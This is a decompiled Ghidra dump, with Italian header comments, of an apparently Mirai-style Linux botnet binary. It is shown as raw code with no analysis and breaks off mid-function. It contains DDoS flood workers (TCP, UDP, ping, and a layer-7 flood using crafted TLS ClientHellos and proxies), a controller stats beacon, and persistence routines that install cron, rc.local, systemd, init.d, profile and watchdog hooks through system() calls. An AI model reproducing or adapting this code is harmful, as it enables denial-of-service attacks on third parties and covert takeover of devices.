// Ripulito: 64 funzioni su 510 (simboli del binario); avvisi di Ghidra rimossi.
// Selezione automatica: il dump completo resta nella cronologia git e nell'archivio locale.

// Function: main @ 00010604

undefined4 main(void)

{
  __pid_t __pid;
  __pid_t __pid_00;
  __pid_t __pid_01;
  
  puts((char *)(DAT_00010698 + 0x10614));
  __pid = fork();
  if (__pid == 0) {
    main_bot();
  }
  else {
    __pid_00 = fork();
    if (__pid_00 == 0) {
      main_killer();
    }
    __pid_01 = fork();
    if (__pid_01 != 0) {
      main_persist();
      waitpid(__pid,(int *)0x0,0);
      waitpid(__pid_00,(int *)0x0,0);
      waitpid(__pid_01,(int *)0x0,0);
      return 0;
    }
    sleep(5);
    main_locker();
  }
  exit(0);
}

// Function: is_low_resource @ 00010a04

undefined4 is_low_resource(void)

{
  int iVar1;
  undefined4 uVar2;
  sysinfo asStack_140 [4];
  
  iVar1 = sysinfo(asStack_140);
  if (iVar1 == 0) {
    if (asStack_140[0].totalram < 0x2000000) {
      uVar2 = 1;
    }
    else {
      uVar2 = 0;
    }
  }
  else {
    uVar2 = 0;
  }
  return uVar2;
}

// Function: stats_thread @ 00010a38

undefined4 stats_thread(int param_1)

{
  long lVar1;
  sysinfo *__info;
  int iVar2;
  int iVar3;
  size_t __n;
  ssize_t sVar4;
  char *__src;
  char acStack_3e8 [256];
  undefined1 auStack_2e8 [4];
  uint local_2e4;
  utsname uStack_1b0;
  
  __src = (char *)(DAT_00010b70 + 0x10a50);
  while( true ) {
    lVar1 = sysconf(0x54);
    __info = (sysinfo *)memset(auStack_2e8,0,0x138);
    iVar2 = sysinfo(__info);
    if (iVar2 == 0) {
      iVar2 = 0;
      if (0 < lVar1) {
        iVar2 = __divsi3((uint)((ulonglong)local_2e4 * 100) >> 0x10 |
                         (int)((ulonglong)local_2e4 * 100 >> 0x20) << 0x10,lVar1);
      }
    }
    else {
      iVar2 = 0;
    }
    iVar3 = uname(&uStack_1b0);
    if (iVar3 != 0) {
      strcpy(uStack_1b0.machine,__src);
    }
    if (99 < iVar2) {
      iVar2 = 100;
    }
    snprintf(acStack_3e8,0x100,(char *)(DAT_00010b74 + 0x10afc),lVar1,iVar2);
    __n = strlen(acStack_3e8);
    sVar4 = send(param_1,acStack_3e8,__n,0x4000);
    if (sVar4 < 1) break;
    sleep(0x3c);
  }
  return 0;
}

// Function: build_clienthello @ 00010b78

int build_clienthello(undefined1 *param_1,char *param_2)

{
  undefined2 uVar1;
  char cVar2;
  size_t __n;
  int iVar3;
  void *pvVar4;
  undefined2 *puVar5;
  undefined1 *puVar6;
  undefined1 *puVar7;
  int iVar8;
  int iVar9;
  int iVar10;
  
  __n = strlen(param_2);
  *param_1 = 0x16;
  puVar6 = param_1 + 0xb;
  param_1[1] = 3;
  param_1[2] = 1;
  param_1[5] = 1;
  param_1[9] = 3;
  param_1[10] = 3;
  if (0xb3 < (int)__n) {
    __n = 0xb4;
  }
  do {
    iVar3 = rand();
    puVar7 = puVar6 + 1;
    *puVar6 = (char)iVar3;
    puVar6 = puVar7;
  } while (puVar7 != param_1 + 0x2b);
  param_1[0x2b] = 0x20;
  puVar6 = param_1 + 0x2c;
  do {
    iVar3 = rand();
    puVar7 = puVar6 + 1;
    *puVar6 = (char)iVar3;
    iVar3 = DAT_00010da8;
    puVar6 = puVar7;
  } while (puVar7 != param_1 + 0x4c);
  param_1[0x4c] = 0;
  param_1[0x4d] = 0x1a;
  puVar6 = param_1 + 0x50;
  puVar5 = (undefined2 *)(iVar3 + 0x10c18);
  do {
    uVar1 = *puVar5;
    puVar6[-1] = (char)uVar1;
    puVar6[-2] = (char)((ushort)uVar1 >> 8);
    puVar6 = puVar6 + 2;
    puVar5 = puVar5 + 1;
  } while (param_1 + 0x6a != puVar6);
  cVar2 = (char)__n;
  param_1[0x6f] = cVar2 + '\x05';
  param_1[0x71] = cVar2 + '\x03';
  param_1[0x74] = cVar2;
  param_1[0x68] = 1;
  param_1[0x69] = 0;
  param_1[0x6c] = 0;
  param_1[0x6d] = 0;
  param_1[0x6e] = 0;
  param_1[0x70] = 0;
  param_1[0x72] = 0;
  param_1[0x73] = 0;
  pvVar4 = memcpy(param_1 + 0x75,param_2,__n);
  *(undefined1 *)((int)pvVar4 + __n) = 0;
  *(undefined1 *)((int)pvVar4 + __n + 7) = 0x1d;
  *(undefined1 *)((int)pvVar4 + __n + 3) = 8;
  *(undefined1 *)((int)pvVar4 + __n + 9) = 0x17;
  *(undefined1 *)((int)pvVar4 + __n + 0x18) = 8;
  *(undefined1 *)((int)pvVar4 + __n + 0xb) = 0x18;
  *(undefined1 *)((int)pvVar4 + __n + 0x1d) = 0x2b;
  *(undefined1 *)((int)pvVar4 + __n + 0xd) = 0xb;
  *(undefined1 *)((int)pvVar4 + __n + 0x1f) = 5;
  iVar3 = __n + 0x25;
  *(undefined1 *)((int)pvVar4 + __n + 1) = 10;
  *(undefined1 *)((int)pvVar4 + __n + 0xf) = 2;
  iVar9 = (int)pvVar4 + (iVar3 - (int)(param_1 + 0x6a)) + -2;
  *(undefined1 *)((int)pvVar4 + __n + 5) = 6;
  *(undefined1 *)((int)pvVar4 + __n + 0x13) = 0xd;
  *(undefined1 *)((int)pvVar4 + __n + 0x15) = 6;
  iVar8 = (int)pvVar4 + (iVar3 - (int)(param_1 + 6)) + -3;
  *(undefined1 *)((int)pvVar4 + __n + 0x16) = 4;
  *(undefined1 *)((int)pvVar4 + __n + 0x19) = 4;
  *(undefined1 *)((int)pvVar4 + __n + 0x1a) = 4;
  *(undefined1 *)((int)pvVar4 + __n + 2) = 0;
  *(undefined1 *)((int)pvVar4 + __n + 4) = 0;
  *(undefined1 *)((int)pvVar4 + __n + 6) = 0;
  *(undefined1 *)((int)pvVar4 + __n + 8) = 0;
  *(undefined1 *)((int)pvVar4 + __n + 10) = 0;
  *(undefined1 *)((int)pvVar4 + __n + 0xc) = 0;
  *(undefined1 *)((int)pvVar4 + __n + 0xe) = 0;
  *(undefined1 *)((int)pvVar4 + __n + 0x10) = 1;
  *(undefined1 *)((int)pvVar4 + __n + 0x11) = 0;
  *(undefined1 *)((int)pvVar4 + __n + 0x12) = 0;
  *(undefined1 *)((int)pvVar4 + __n + 0x14) = 0;
  *(undefined1 *)((int)pvVar4 + __n + 0x17) = 3;
  *(undefined1 *)((int)pvVar4 + __n + 0x1b) = 1;
  *(undefined1 *)((int)pvVar4 + __n + 0x1c) = 0;
  *(undefined1 *)((int)pvVar4 + __n + 0x1e) = 0;
  *(undefined1 *)((int)pvVar4 + __n + 0x20) = 4;
  *(undefined1 *)((int)pvVar4 + __n + 0x22) = 4;
  *(undefined1 *)((int)pvVar4 + __n + 0x21) = 3;
  *(undefined1 *)((int)pvVar4 + __n + 0x23) = 3;
  *(undefined1 *)((int)pvVar4 + __n + 0x24) = 3;
  param_1[0x6a] = (char)((uint)iVar9 >> 8);
  iVar10 = (int)pvVar4 + (iVar3 - (int)(param_1 + 3)) + -2;
  param_1[6] = (char)((uint)iVar8 >> 0x10);
  param_1[7] = (char)((uint)iVar8 >> 8);
  param_1[0x6b] = (char)iVar9;
  param_1[8] = (char)iVar8;
  param_1[3] = (char)((uint)iVar10 >> 8);
  param_1[4] = (char)iVar10;
  return (int)pvVar4 + (iVar3 - (int)param_1);
}

// Function: stamp @ 00010dac

void stamp(void)

{
  int iVar1;
  undefined8 local_40;
  undefined4 local_34;
  undefined4 local_30;
  undefined4 local_2c;
  
  local_40 = __time64(0);
  iVar1 = DAT_00010e04 + 0x10dc8;
  __localtime64_r(&local_40,&local_34);
  printf((char *)(DAT_00010e08 + 0x10dec),local_2c,local_30,local_34);
  fflush_unlocked((FILE *)**(undefined4 **)(iVar1 + DAT_00010e0c));
  return;
}

// Function: set_affinity @ 00010e10

void set_affinity(undefined4 param_1)

{
  long lVar1;
  long lVar2;
  pthread_t __th;
  uint extraout_r1;
  int extraout_r1_00;
  uint extraout_r1_01;
  int iVar3;
  uint uVar4;
  cpu_set_t cStack_98;
  
  memset(&cStack_98,0,0x80);
  lVar1 = sysconf(0x54);
  __aeabi_idivmod(param_1,lVar1);
  if (extraout_r1 < 0x400) {
    lVar1 = sysconf(0x54);
    lVar2 = sysconf(0x54);
    __aeabi_idivmod(param_1,lVar2);
    iVar3 = extraout_r1_00 + 7;
    if (-1 < extraout_r1_00) {
      iVar3 = extraout_r1_00;
    }
    __aeabi_idivmod(param_1,lVar1);
    uVar4 = iVar3 >> 3 & 0xfffffffc;
    *(uint *)((int)cStack_98.__bits + uVar4) =
         *(uint *)((int)cStack_98.__bits + uVar4) | 1 << (extraout_r1_01 & 0x1f);
  }
  __th = thrd_current();
  pthread_setaffinity_np(__th,0x80,&cStack_98);
  return;
}

// Function: rst_close @ 00010eb8

void rst_close(int param_1)

{
  undefined4 local_10;
  undefined4 local_c;
  
  local_c = 0;
  local_10 = 1;
  setsockopt(param_1,1,0xd,&local_10,8);
  close(param_1);
  return;
}

// Function: rnd_buf @ 00010ef4

void rnd_buf(int param_1,int param_2,uint *param_3)

{
  int iVar1;
  int iVar2;
  
  for (iVar2 = 0; iVar2 < param_2; iVar2 = iVar2 + 1) {
    iVar1 = rand_r(param_3);
    *(char *)(param_1 + iVar2) = (char)iVar1;
  }
  return;
}

// Function: ms @ 00010f24

undefined8 ms(uint param_1,int param_2,int param_3,undefined4 param_4)

{
  uint uVar1;
  uint uVar2;
  uint local_18;
  int local_14;
  int local_10;
  undefined4 uStack_c;
  
  local_18 = param_1;
  local_14 = param_2;
  local_10 = param_3;
  uStack_c = param_4;
  __clock_gettime64(1,&local_18);
  uVar1 = (uint)((ulonglong)local_18 * 1000);
  uVar2 = (int)((longlong)local_10 * (longlong)DAT_00010f6c >> 0x32) - (local_10 >> 0x1f);
  return CONCAT44(local_14 * 1000 + (int)((ulonglong)local_18 * 1000 >> 0x20) + ((int)uVar2 >> 0x1f)
                  + (uint)CARRY4(uVar1,uVar2),uVar1 + uVar2);
}

// Function: ping_worker @ 00010f70

undefined4 ping_worker(int *param_1)

{
  longlong lVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  void *__buf;
  bool bVar5;
  undefined8 uVar6;
  sockaddr local_30;
  
  iVar3 = *param_1;
  lVar1 = ms();
  __buf = (void *)(DAT_00011058 + 0x10f9c);
  lVar1 = (longlong)*(int *)(iVar3 + 0x1cc) * 1000 + lVar1;
  iVar4 = (int)((ulonglong)lVar1 >> 0x20);
  set_affinity(param_1[1]);
  memset(&local_30,0,0x10);
  local_30.sa_family = 2;
  local_30.sa_data._0_2_ = htons((uint16_t)*(undefined4 *)(iVar3 + 0x1c8));
  local_30.sa_data._2_4_ = *(undefined4 *)(iVar3 + 4);
  while( true ) {
    uVar6 = ms();
    iVar3 = (int)((ulonglong)uVar6 >> 0x20);
    bVar5 = (uint)uVar6 < (uint)lVar1;
    if ((int)(iVar3 - (iVar4 + (uint)bVar5)) < 0 ==
        (SBORROW4(iVar3,iVar4) != SBORROW4(iVar3 - iVar4,(uint)bVar5))) break;
    iVar3 = socket(2,1,0);
    if (-1 < iVar3) {
      iVar2 = connect(iVar3,&local_30,0x10);
      if (iVar2 == 0) {
        send(iVar3,__buf,4,0x4000);
      }
      close(iVar3);
    }
    usleep(1000);
  }
  free(param_1);
  return 0;
}

// Function: tcp_worker @ 0001105c

undefined4 tcp_worker(int *param_1)

{
  longlong lVar1;
  __useconds_t __useconds;
  int iVar2;
  int iVar3;
  size_t __n;
  void *__buf;
  uint uVar4;
  int iVar5;
  int *piVar6;
  int iVar7;
  bool bVar8;
  undefined8 uVar9;
  uint local_53c;
  sockaddr local_538;
  int local_528 [64];
  undefined1 auStack_428 [1028];
  
  piVar6 = (int *)*param_1;
  local_53c = DAT_00011260 * param_1[1] ^ piVar6[0x76];
  iVar7 = *piVar6;
  lVar1 = ms();
  lVar1 = (longlong)piVar6[0x73] * 1000 + lVar1;
  uVar4 = (uint)lVar1;
  iVar5 = (int)((ulonglong)lVar1 >> 0x20);
  set_affinity(param_1[1]);
  memset(&local_538,0,0x10);
  local_538.sa_family = 2;
  local_538.sa_data._0_2_ = htons((uint16_t)piVar6[0x72]);
  local_538.sa_data._2_4_ = piVar6[1];
  rnd_buf(auStack_428,0x400,&local_53c);
  if (iVar7 == 0xb) {
    memset(local_528,0xff,0x100);
    __useconds = DAT_00011268;
    __buf = (void *)(DAT_00011264 + 0x11124);
    while( true ) {
      uVar9 = ms();
      iVar7 = (int)((ulonglong)uVar9 >> 0x20);
      bVar8 = (uint)uVar9 < uVar4;
      if ((int)(iVar7 - (iVar5 + (uint)bVar8)) < 0 ==
          (SBORROW4(iVar7,iVar5) != SBORROW4(iVar7 - iVar5,(uint)bVar8))) break;
      iVar7 = 0x40;
      piVar6 = local_528;
      do {
        if (*piVar6 < 0) {
          iVar2 = socket(2,1,0);
          *piVar6 = iVar2;
          if ((-1 < iVar2) && (iVar3 = connect(iVar2,&local_538,0x10), iVar3 < 0)) {
            close(iVar2);
            *piVar6 = -1;
          }
        }
        else {
          send(*piVar6,__buf,1,0x4000);
        }
        iVar7 = iVar7 + -1;
        piVar6 = piVar6 + 1;
      } while (iVar7 != 0);
      usleep(__useconds);
    }
    iVar5 = 0;
    piVar6 = local_528;
    do {
      if (-1 < *piVar6) {
        close(*piVar6);
      }
      iVar5 = iVar5 + 1;
      piVar6 = piVar6 + 1;
    } while (iVar5 != 0x40);
  }
  else {
    while( true ) {
      uVar9 = ms();
      iVar2 = (int)((ulonglong)uVar9 >> 0x20);
      bVar8 = (uint)uVar9 < uVar4;
      if ((int)(iVar2 - (iVar5 + (uint)bVar8)) < 0 ==
          (SBORROW4(iVar2,iVar5) != SBORROW4(iVar2 - iVar5,(uint)bVar8))) break;
      iVar2 = socket(2,1,0);
      if (-1 < iVar2) {
        iVar3 = connect(iVar2,&local_538,0x10);
        if (iVar3 == 0) {
          if (iVar7 == 10) {
            __n = 1;
          }
          else {
            __n = 0x400;
          }
          send(iVar2,auStack_428,__n,0x4000);
          rst_close(iVar2);
        }
        else {
          close(iVar2);
        }
      }
    }
  }
  free(param_1);
  return 0;
}

// Function: udp_worker @ 0001126c

undefined4 udp_worker(int *param_1)

{
  longlong lVar1;
  int iVar2;
  int __fd;
  undefined1 *puVar3;
  uint uVar4;
  int iVar5;
  int extraout_r1;
  undefined1 *__buf;
  int extraout_r1_00;
  size_t __n;
  uint uVar6;
  uint uVar7;
  int *piVar8;
  int iVar9;
  int iVar10;
  bool bVar11;
  undefined8 uVar12;
  uint local_58;
  int local_54;
  undefined1 local_41;
  uint local_40 [2];
  sockaddr local_38;
  
  piVar8 = (int *)*param_1;
  local_40[0] = DAT_00011544 * param_1[1] ^ piVar8[0x76];
  iVar9 = *piVar8;
  uVar6 = piVar8[0x74];
  lVar1 = ms();
  iVar10 = piVar8[0x73];
  set_affinity(param_1[1]);
  memset(&local_38,0,0x10);
  local_38.sa_family = 2;
  local_38.sa_data._0_2_ = htons((uint16_t)piVar8[0x72]);
  local_38.sa_data._2_4_ = piVar8[1];
  __fd = socket(2,2,0);
  if (__fd < 0) goto LAB_00011304;
  local_40[1] = 0x800000;
  setsockopt(__fd,1,7,local_40 + 1,4);
  if (iVar9 - 2U < 2) {
    uVar7 = 1;
  }
  else {
    uVar7 = DAT_00011548;
    if (iVar9 != 4) {
      if (iVar9 == 0x13) {
        if ((int)uVar6 < 1) {
          uVar7 = 0x20;
        }
        else {
LAB_0001137c:
          uVar7 = uVar6;
          if ((int)DAT_0001154c <= (int)uVar6) {
            uVar7 = DAT_0001154c;
          }
        }
      }
      else {
        if (0 < (int)uVar6) goto LAB_0001137c;
        uVar7 = 0x5c0;
      }
    }
  }
  puVar3 = (undefined1 *)malloc(uVar7);
  iVar2 = DAT_00011550;
  if (puVar3 != (undefined1 *)0x0) {
    lVar1 = (longlong)iVar10 * 1000 + lVar1;
    rnd_buf(puVar3,uVar7,local_40);
    iVar10 = DAT_00011554;
    while( true ) {
      uVar12 = ms();
      iVar5 = (int)((ulonglong)uVar12 >> 0x20);
      local_58 = (uint)lVar1;
      bVar11 = (uint)uVar12 < local_58;
      local_54 = (int)((ulonglong)lVar1 >> 0x20);
      if ((int)(iVar5 - (local_54 + (uint)bVar11)) < 0 ==
          (SBORROW4(iVar5,local_54) != SBORROW4(iVar5 - local_54,(uint)bVar11))) break;
      __buf = puVar3;
      __n = uVar7;
      switch(iVar9 - 2U) {
      case 0:
        goto LAB_000114f4;
      case 1:
        goto LAB_000114f4;
      case 2:
        break;
      case 3:
        for (uVar6 = 0; uVar6 != (uVar7 & 0xfffffffe); uVar6 = uVar6 + 2) {
          uVar4 = rand_r(local_40);
          sprintf(puVar3 + uVar6,(char *)(iVar2 + 0x113d4),uVar4 & 0xff);
        }
        break;
      case 4:
        goto LAB_000114b0;
      case 5:
LAB_000114b0:
        iVar5 = rand_r(local_40);
        __aeabi_idivmod(iVar5,6);
        __buf = *(undefined1 **)(DAT_00011558 + 0x114d4 + extraout_r1 * 4);
        __n = *(size_t *)(iVar10 + extraout_r1 * 4 + 0x113f4);
        break;
      case 6:
        break;
      case 7:
        break;
      case 8:
        break;
      case 9:
        break;
      case 10:
        break;
      case 0xb:
LAB_000114f4:
        local_41 = 0x58;
        __buf = &local_41;
        __n = 1;
        break;
      case 0xc:
        break;
      case 0xd:
        break;
      case 0xe:
        break;
      case 0xf:
        break;
      case 0x10:
        break;
      case 0x11:
        iVar5 = rand_r(local_40);
        __aeabi_idivmod(iVar5,0x1c);
        __n = extraout_r1_00 + 4;
      }
      sendto(__fd,__buf,__n,0,&local_38,0x10);
    }
    free(puVar3);
  }
  close(__fd);
LAB_00011304:
  free(param_1);
  return 0;
}

// Function: spawn @ 0001155c

int spawn(__start_routine *param_1,void *param_2)

{
  int iVar1;
  pthread_t pStack_38;
  pthread_attr_t pStack_34;
  
  pthread_attr_init(&pStack_34);
  pthread_attr_setstacksize(&pStack_34,0x8000);
  pthread_attr_setdetachstate(&pStack_34,1);
  iVar1 = pthread_create(&pStack_38,&pStack_34,param_1,param_2);
  pthread_attr_destroy(&pStack_34);
  return iVar1;
}

// Function: atk_run @ 000115bc

undefined4 atk_run(uint *param_1)

{
  long lVar1;
  undefined4 *puVar2;
  int iVar3;
  int *__dest;
  void *pvVar4;
  int iVar5;
  int extraout_r1;
  undefined4 *puVar6;
  uint uVar7;
  void *pvVar8;
  void *pvVar9;
  void *pvVar10;
  int iVar11;
  int iVar12;
  int iVar13;
  uint uVar14;
  
  uVar7 = *param_1;
  uVar14 = param_1[0x75];
  if (0xb < (int)uVar7) {
    if (uVar7 - 0xc < 0xb) {
      if ((DAT_00011874 & 1 << (uVar7 & 0xff)) == 0) {
        if ((1 << (uVar7 & 0xff) & 0x204000U) == 0) {
          if (uVar7 == 0xd) {
            iVar12 = DAT_00011878 + 0x1171c;
          }
          else {
            iVar12 = DAT_0001188c + 0x117a0;
          }
        }
        else {
          iVar12 = 0;
          uVar14 = 0;
        }
      }
      else {
        iVar12 = DAT_00011888 + 0x11794;
      }
    }
    else {
      iVar12 = DAT_00011880 + 0x1177c;
    }
    goto LAB_000115e8;
  }
  if ((int)uVar7 < 1) {
    iVar12 = DAT_00011860 + 0x115ec;
    goto LAB_000115e8;
  }
  switch(uVar7) {
  case 1:
    goto LAB_00011758;
  case 2:
    break;
  case 3:
    goto LAB_00011758;
  case 4:
    break;
  case 5:
    break;
  case 6:
    break;
  case 7:
    goto LAB_00011758;
  case 8:
LAB_00011758:
    iVar12 = DAT_0001187c + 0x11764;
    goto LAB_000115e8;
  case 9:
    goto LAB_0001177c;
  case 10:
    goto LAB_0001177c;
  case 0xb:
LAB_0001177c:
    iVar12 = DAT_00011884 + 0x11788;
    goto LAB_000115e8;
  }
  iVar12 = DAT_00011890 + 0x117ac;
LAB_000115e8:
  if (uVar7 == 0x15 || uVar7 == 0xe) {
    lVar1 = sysconf(0x54);
    if (*param_1 == 0x15) {
      iVar11 = DAT_00011864 * lVar1;
      iVar3 = iVar11;
      if (iVar11 < 400) {
        iVar3 = 400;
      }
      if (iVar11 < 300) {
        iVar11 = 300;
      }
    }
    else {
      iVar3 = (lVar1 + 1) * 2;
      iVar11 = 100;
    }
    pvVar8 = (void *)(DAT_00011868 + 0x11640);
    pvVar9 = (void *)(DAT_0001186c + 0x1164c);
    pvVar10 = (void *)(DAT_00011870 + 0x11658);
    for (iVar13 = 0; iVar13 < iVar3 + iVar11; iVar13 = iVar13 + 1) {
      puVar2 = (undefined4 *)malloc(8);
      __dest = (int *)malloc(0x1dc);
      if (__dest == (int *)0x0 || puVar2 == (undefined4 *)0x0) {
LAB_000117d0:
        free(puVar2);
        free(__dest);
      }
      else {
        pvVar4 = memcpy(__dest,param_1,0x1dc);
        uVar7 = *param_1;
        if (uVar7 == 0x15) {
          if (iVar13 < iVar3) {
            puVar6 = (undefined4 *)0xf;
          }
          else {
            puVar6 = (undefined4 *)0x14;
          }
        }
        else if (iVar13 < iVar3) {
          puVar6 = (undefined4 *)0x0;
        }
        else {
          puVar6 = (undefined4 *)0xa;
        }
        *__dest = (int)puVar6;
        if (uVar7 == 0x15) {
          puVar6 = puVar2;
          pvVar4 = pvVar10;
        }
        *puVar2 = __dest;
        puVar2[1] = iVar13;
        if ((uVar7 != 0x15) && (pvVar4 = pvVar8, puVar6 = puVar2, iVar3 <= iVar13)) {
          pvVar4 = pvVar9;
        }
        iVar5 = spawn(pvVar4,puVar6);
        if (iVar5 != 0) goto LAB_000117d0;
      }
    }
    if ((int)uVar14 < 1) {
      uVar14 = 4;
    }
    uVar7 = 0;
    do {
      puVar2 = (undefined4 *)malloc(8);
      if (puVar2 != (undefined4 *)0x0) {
        *puVar2 = param_1;
        puVar2[1] = uVar7;
        iVar3 = spawn(iVar12,puVar2);
        if (iVar3 != 0) {
          free(puVar2);
        }
      }
      uVar7 = uVar7 + 1;
    } while (uVar14 != uVar7);
  }
  usleep(param_1[0x73] * 1000);
  do {
    ms();
  } while (extraout_r1 < 0);
  sleep(1);
  free(param_1);
  return 0;
}

// Function: install_cron @ 00011894

void install_cron(void)

{
  char acStack_408 [1024];
  
  snprintf(acStack_408,0x400,(char *)(DAT_00011908 + 0x118c4),DAT_0001190c + 0x118c0,
           DAT_00011904 + 0x118ac);
  system(acStack_408);
  snprintf(acStack_408,0x400,(char *)(DAT_00011914 + 0x118e8),DAT_00011910 + 0x118e4);
  system(acStack_408);
  return;
}

// Function: install_rc_local @ 00011918

void install_rc_local(void)

{
  char acStack_408 [1024];
  
  snprintf(acStack_408,0x400,(char *)(DAT_00011954 + 0x11938),DAT_00011950 + 0x11934);
  system(acStack_408);
  return;
}

// Function: install_systemd @ 00011958

void install_systemd(void)

{
  char acStack_808 [2048];
  
  snprintf(acStack_808,0x800,(char *)(DAT_00011994 + 0x11978),DAT_00011990 + 0x11974);
  system(acStack_808);
  return;
}

// Function: install_initd @ 00011998

void install_initd(void)

{
  char acStack_808 [2048];
  
  snprintf(acStack_808,0x800,(char *)(DAT_000119e0 + 0x119bc),DAT_000119dc + 0x119b4,
           DAT_000119dc + 0x119b4);
  system(acStack_808);
  return;
}

// Function: install_profiles @ 000119e4

void install_profiles(void)

{
  int iVar1;
  char acStack_410 [1028];
  
  iVar1 = DAT_00011a48 + 0x11a04;
  snprintf(acStack_410,0x400,(char *)(DAT_00011a4c + 0x11a0c),iVar1);
  system(acStack_410);
  snprintf(acStack_410,0x400,(char *)(DAT_00011a50 + 0x11a2c),iVar1);
  system(acStack_410);
  return;
}

// Function: copy_to_hidden @ 00011a54

void copy_to_hidden(void)

{
  int iVar1;
  char acStack_408 [1024];
  
  iVar1 = DAT_00011a9c + 0x11a70;
  snprintf(acStack_408,0x400,(char *)(DAT_00011aa0 + 0x11a78),iVar1,iVar1,iVar1);
  system(acStack_408);
  return;
}

// Function: install_watchdog @ 00011aa4

void install_watchdog(void)

{
  char acStack_808 [2048];
  
  snprintf(acStack_808,0x800,(char *)(DAT_00011b04 + 0x11ae0),DAT_00011b08 + 0x11adc,
           DAT_00011b00 + 0x11acc,DAT_00011afc + 0x11abc);
  system(acStack_808);
  return;
}

// Function: watchdog_thread @ 00011b0c

void watchdog_thread(void)

{
  int __oflag;
  int __fd;
  char *__file;
  void *__buf;
  
  __oflag = DAT_00011b60;
  __file = (char *)(DAT_00011b58 + 0x11b24);
  __buf = (void *)(DAT_00011b5c + 0x11b28);
  do {
    __fd = open(__file,__oflag);
    if (-1 < __fd) {
      write(__fd,__buf,1);
      close(__fd);
    }
    sleep(0xf);
  } while( true );
}

// Function: resolve @ 00011b64

hostent * resolve(char *param_1,hostent *param_2)

{
  hostent *phVar1;
  hostent *local_c;
  
  local_c = param_2;
  phVar1 = (hostent *)inet_addr(param_1);
  if ((phVar1 == (hostent *)0xffffffff) &&
     (phVar1 = gethostbyname(param_1), phVar1 != (hostent *)0x0)) {
    if (phVar1->h_addrtype == 2) {
      memcpy(&local_c,*phVar1->h_addr_list,4);
      phVar1 = local_c;
    }
    else {
      phVar1 = (hostent *)0x0;
    }
  }
  return phVar1;
}

// Function: l7_worker @ 00011bb8

undefined4 l7_worker(undefined4 *param_1)

{
  longlong lVar1;
  int iVar2;
  int iVar3;
  size_t sVar4;
  int iVar5;
  ssize_t sVar6;
  char *pcVar7;
  int iVar8;
  int iVar9;
  char extraout_r1;
  int *piVar10;
  int extraout_r1_00;
  int extraout_r1_01;
  int *piVar11;
  int extraout_r1_02;
  int extraout_r1_03;
  int extraout_r1_04;
  int extraout_r1_05;
  int extraout_r1_06;
  int extraout_r1_07;
  int extraout_r1_08;
  int extraout_r1_09;
  int iVar12;
  int *piVar13;
  uint uVar14;
  undefined4 uVar15;
  bool bVar16;
  undefined8 uVar17;
  char *pcVar18;
  uint local_14a8;
  int local_14a4;
  uint local_1490;
  uint16_t local_148c [2];
  sockaddr local_1488;
  sockaddr local_1478;
  undefined1 auStack_1468 [64];
  char local_1428 [200];
  undefined1 auStack_1360 [824];
  char acStack_1028 [4100];
  
  piVar13 = (int *)*param_1;
  iVar12 = *piVar13;
  lVar1 = ms();
  lVar1 = (longlong)piVar13[0x73] * 1000 + lVar1;
  set_affinity(param_1[1]);
  memset(&local_1488,0,0x10);
  local_1488.sa_family = 2;
  local_1488.sa_data._0_2_ = htons((uint16_t)piVar13[0x72]);
  local_1488.sa_data._2_4_ = piVar13[1];
  do {
    while( true ) {
      do {
        uVar17 = ms();
        iVar2 = (int)((ulonglong)uVar17 >> 0x20);
        local_14a8 = (uint)lVar1;
        bVar16 = (uint)uVar17 < local_14a8;
        local_14a4 = (int)((ulonglong)lVar1 >> 0x20);
        if ((int)(iVar2 - (local_14a4 + (uint)bVar16)) < 0 ==
            (SBORROW4(iVar2,local_14a4) != SBORROW4(iVar2 - local_14a4,(uint)bVar16))) {
          free(param_1);
          return 0;
        }
        iVar2 = socket(2,1,0);
      } while (iVar2 < 0);
      local_1428[0] = '\x03';
      local_1428[1] = '\0';
      local_1428[2] = '\0';
      local_1428[3] = '\0';
      local_1428[4] = '\0';
      local_1428[5] = '\0';
      local_1428[6] = '\0';
      local_1428[7] = '\0';
      local_1428[8] = '\0';
      local_1428[9] = '\0';
      local_1428[10] = '\0';
      local_1428[0xb] = '\0';
      local_1428[0xc] = '\0';
      local_1428[0xd] = '\0';
      local_1428[0xe] = '\0';
      local_1428[0xf] = '\0';
      setsockopt(iVar2,1,0x42,local_1428,0x10);
      setsockopt(iVar2,1,0x43,local_1428,0x10);
      iVar3 = connect(iVar2,&local_1488,0x10);
      if (iVar3 < 0) goto LAB_00011d10;
      if (iVar12 == 0xf) {
        if ((char)piVar13[2] == '\0') {
          piVar10 = (int *)(DAT_00012350 + 0x11d40);
        }
        else {
          piVar10 = piVar13 + 2;
        }
        sVar4 = build_clienthello(local_1428,piVar10);
        send(iVar2,local_1428,sVar4,0x4000);
        goto LAB_00011d58;
      }
      if (iVar12 != 0x11) break;
      iVar3 = rand_r(&local_1490);
      __aeabi_idivmod(iVar3,5);
      iVar3 = sscanf(*(char **)(DAT_00012354 + extraout_r1_00 * 4 + 0x11db0),
                     (char *)(DAT_00012358 + 0x11dac),auStack_1468,local_148c);
      if ((iVar3 == 2) && (iVar3 = socket(2,1,0), -1 < iVar3)) {
        memset(&local_1478,0,0x10);
        local_1478.sa_family = 2;
        local_1478.sa_data._0_2_ = htons(local_148c[0]);
        local_1478.sa_data._2_4_ = resolve(auStack_1468);
        if ((local_1478.sa_data._2_4_ != 0) && (iVar5 = connect(iVar3,&local_1478,0x10), iVar5 == 0)
           ) {
          piVar10 = piVar13 + 2;
          snprintf(acStack_1028,0x1000,(char *)(DAT_0001235c + 0x11e50),piVar10,piVar13[0x72],
                   piVar10,piVar13[0x72]);
          sVar4 = strlen(acStack_1028);
          send(iVar3,acStack_1028,sVar4,0x4000);
          sVar6 = recv(iVar3,local_1428,0x7f,0);
          if (0 < sVar6) {
            local_1428[sVar6] = '\0';
            pcVar7 = strstr(local_1428,(char *)(DAT_00012360 + 0x11eb8));
            if (pcVar7 != (char *)0x0) {
              iVar5 = rand_r(&local_1490);
              __aeabi_idivmod(iVar5,6);
              snprintf(acStack_1028,0x1000,(char *)(DAT_00012368 + 0x11eec),piVar13 + 0x42,piVar10,
                       *(undefined4 *)(DAT_00012364 + extraout_r1_01 * 4 + 0x11f14));
              sVar4 = strlen(acStack_1028);
              send(iVar3,acStack_1028,sVar4,0x4000);
              close(iVar3);
              goto LAB_00011d10;
            }
          }
        }
        close(iVar3);
      }
LAB_00011f38:
      iVar3 = 0x10;
      iVar5 = DAT_0001236c + 0x11f48;
      do {
        uVar17 = ms();
        iVar9 = (int)((ulonglong)uVar17 >> 0x20);
        bVar16 = (uint)uVar17 < local_14a8;
